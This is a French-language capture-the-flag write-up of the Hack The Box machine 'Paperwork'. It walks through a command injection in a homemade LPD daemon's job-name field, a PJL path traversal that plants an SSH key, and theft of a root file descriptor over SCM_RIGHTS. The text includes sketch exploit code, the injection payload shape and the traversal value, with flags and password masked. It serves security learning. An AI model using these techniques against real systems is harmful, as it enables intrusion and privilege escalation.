---
title: "HTB Paperwork — injection de commande dans un démon LPD et fuite de descripteur root"
date: 2026-12-09 01:40:00 +0100
categories: [CTF, Hack The Box]
tags: [htb, linux, lpd, command-injection, pjl, scm-rights, privilege-escalation]
author: k3u5
description: "Machine Paperwork : un service d'archivage LPD maison contient une injection de commande, une traversée de chemin dans un fichier PJL permet de déposer une clé SSH, et une fuite de descripteur sur une socket Unix donne le mot de passe root."
permalink: /posts/htb-paperwork/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | Hack The Box |
| Machine | Paperwork |
| Système | Linux (Ubuntu) |
| Difficulté | Facile |
| Catégorie | Web, protocole LPD, socket Unix, élévation de privilèges |
| Objectifs | `user` et `root` |

Paperwork est un challenge « protocole maison » : l'intérêt n'est pas dans une CVE, mais dans la
lecture du code d'un service artisanal. C'est aussi l'une des rares machines où le code source de
la cible est **fourni** — ce qui permet de vérifier la vulnérabilité dans le code plutôt que de la
supposer.

## 1. Reconnaissance

```text
22/tcp    open  ssh             OpenSSH 10.0p2 Ubuntu
80/tcp    open  http            nginx 1.28.0 (Ubuntu), 301 -> http://paperwork.htb/
1515/tcp  open  ifor-protocol   (service non identifié par nmap)
```

Le port 1515 est le mystère de la machine : nmap ne sait pas le nommer. C'est précisément là
qu'il faut regarder.

## 2. Énumération

Le site est une intranet de service d'archivage de documents. La page d'accueil contient les
informations qui manquaient :

- le spooler s'appelle `PRN-ARCHIVE-01` ;
- le protocole est explicitement annoncé : **RFC 1179**, c'est-à-dire le protocole LPD
  (Line Printer Daemon) ;
- la file d'attente visée est `archive_intake` ;
- un lien de téléchargement pointe vers une archive des sources : `/download/archive` →
  `paperwork-archive-v1.02.zip`.

Autrement dit, la machine donne le protocole **et** le code. C'est une invitation à lire plutôt
qu'à fuzzer.

## 3. La vulnérabilité

Dans le `server.py` extrait de l'archive, le traitement du nom de job est explicite :

```python
job_name = line[1:]                     # ligne 'J<nom>' du fichier de contrôle LPD
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

Le nom de job — une donnée fournie par le client, sur un protocole **sans authentification** —
est interpolé dans une commande passée à un shell. C'est une injection de commande de manuel.

Deuxième défaut, dans la gestion des fichiers **PJL** (Printer Job Language) : le nom de fichier
n'est pas validé, ce qui autorise une traversée de chemin. Un chemin comme
`NAME="0:/../.ssh/authorized_keys"` fait écrire le spooler hors de son répertoire.

Troisième défaut, le plus élégant : un démon de gestion écoute sur une socket Unix
`/run/paperwork/mgmt.sock`. Sa logique peut être détournée en « empoisonnant » un fichier de log
avec le mot `FSUPLOAD`, ce qui force une branche de code dite de *lockdown*. Dans cette branche,
le démon transmet un descripteur de fichier via `SCM_RIGHTS` sur `recvmsg()` — et ce descripteur
pointe sur **un fichier appartenant à root**.

## 4. Exploitation

Le protocole LPD est simple : une commande d'octet (`\x02`) suivie du nom de file, puis la même
commande avec la longueur du fichier de contrôle. L'injection se glisse dans la ligne `J`.

```python
# exploit/lpd_rce.py — principe
payload = f"J'; {commande} #"
envoi(b"\x02archive_intake\n")
envoi(f"\x02{len(cf)}\n".encode() + cf)
```

Résultat immédiat, confirmé dans le transcript de session :

```text
uid=7(lp) gid=7(lp) groups=7(lp)
```

Le compte `lp` (line printer) est l'utilisateur historique des files d'impression : peu de
droits, mais membre de groupes utiles et capable d'écrire dans le spool.

Pour conserver un shell confortable, plutôt qu'un reverse shell fragile, j'ai utilisé la bonne
vieille technique des **deux FIFOs** : un tube pour l'entrée, un pour la sortie, ce qui simule un
terminal à travers un protocole sans session.

L'étape suivante utilise la traversée PJL pour écrire une clé publique SSH dans
`/home/archivist/.ssh/authorized_keys`. On passe de `lp` à `archivist` :

```bash
ssh -i loot/archivist archivist@<cible>
# uid=1000(archivist)
```

Le premier objectif est dans `/home/archivist/user.txt`.

## 5. Élévation de privilèges

Reste à exploiter la fuite de descripteur. Après avoir empoisonné `commands.log` avec le
marqueur `FSUPLOAD`, le démon de gestion renvoie un descripteur de fichier root via
`SCM_RIGHTS` sur la socket Unix. Il ne reste qu'à lire le contenu de ce descripteur :

```python
# exploit/admin_pass_leak.py — principe
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")
# ... déclenchement de la branche lockdown ...
fd = array.array("i", [0])
scm, _, _, ancdata = sock.recvmsg(4096, socket.CMSG_LEN(4))
for niveau, type_msg, donnees in ancdata:
    if niveau == socket.SOL_SOCKET and type_msg == socket.SCM_RIGHTS:
        fd.frombytes(donnees[:4])
        fichier = os.read(fd[0], 4096)
```

Le fichier transmis contient une ligne `ADMIN_PASSWORD=[MOT DE PASSE MASQUÉ]`. Ce mot de passe
permet de passer root :

```bash
su -c 'cat /root/root.txt'
# uid=0(root)
```

## 6. Difficultés et fausses pistes

- **Le port 1515 n'était pas identifiable par nmap.** La solution n'était pas un scan plus
  agressif mais la lecture de la page web, qui nomme le protocole (RFC 1179). Un service inconnu
  se résout souvent par la documentation, pas par le fuzzing.
- **Le ZIP fourni n'est pas un cadeau empoisonné mais une aide** : sans lui, l'injection aurait
  été détectable seulement par tâtonnement.
- Un script de shell (`sh.py`) contient un chemin obsolète, dû au renommage du dossier de
  travail. Il faut noter ce point : un exploit qui dépend d'un chemin absolu n'est pas
  reproductible tel quel.

## 7. Récupération des objectifs

| Objectif | Emplacement | Statut |
|---|---|---|
| user | `/home/archivist/user.txt` | obtenu (`uid=1000`) |
| root | `/root/root.txt` | obtenu (`uid=0(root)`) |

Valeurs masquées : `[FLAG MASQUÉE]`.

## 8. Ce que j'ai appris

1. **Un protocole ancien n'est pas un protocole sûr.** LPD (RFC 1179) n'a aucune notion
   d'authentification : toute validation doit être faite par l'application, et ici elle manquait.
2. **`SCM_RIGHTS` est un vecteur de privilèges à part entière.** Passer un descripteur, c'est
   passer un accès — un démon root qui transmet un fd transmet ses droits.
3. **Les FIFOs restent utiles** pour obtenir un shell interactif à travers un canal non
   interactif.
4. **Lire le code fourni est une compétence** : la vulnérabilité était visible à la ligne près,
   sans aucune hypothèse à formuler.

## 9. Références

- RFC 1179 — Line Printer Daemon Protocol
- PJL (Printer Job Language) et traversée de chemin
- `SCM_RIGHTS` et transmission de descripteurs sur sockets Unix

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
